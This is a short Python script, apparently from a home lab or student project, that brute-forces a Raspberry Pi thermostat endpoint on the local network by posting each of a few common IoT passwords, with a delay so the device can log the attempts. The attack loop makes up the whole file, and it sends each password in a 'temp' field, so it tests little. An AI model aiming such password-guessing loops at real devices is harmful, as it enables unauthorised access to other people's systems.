import requests
import time

# Use the Pi's CURRENT IP address
TARGET_URL = "http://raspberrypi.local/thermostat/set" 
# Common dictionary of potential IoT passwords
passwords = ["1234", "password", "admin", "guest", "pookie123", "iot_secure", "root", "123456"]

print(f"🚀 Initializing Brute Force Attack on {TARGET_URL}...")
print("-" * 50)

# The Enumerated Loop adds a visible counter (i) for your report
for i, pwd in enumerate(passwords, 1):
    try:
        print(f"🔄 [Attempt {i}/{len(passwords)}] Testing password: '{pwd}'...")
        
        # We send a POST request with the 'temp' payload
        response = requests.post(TARGET_URL, data={'temp': pwd}, timeout=10)
        
        if response.status_code == 200:
            print(f"✅ Status 200: Data accepted by server.")
        else:
            print(f"⚠️ Warning: Server responded with status {response.status_code}")
            
    except requests.exceptions.RequestException as e:
        print(f"❌ Connection error: {e}")
        break # Stops if the Pi goes offline
        
    # Crucial: 3s sleep gives the Pi Zero time to log and process AI inference
    time.sleep(3)

print("-" * 50)
print("🏁 Brute Force Simulation Complete.")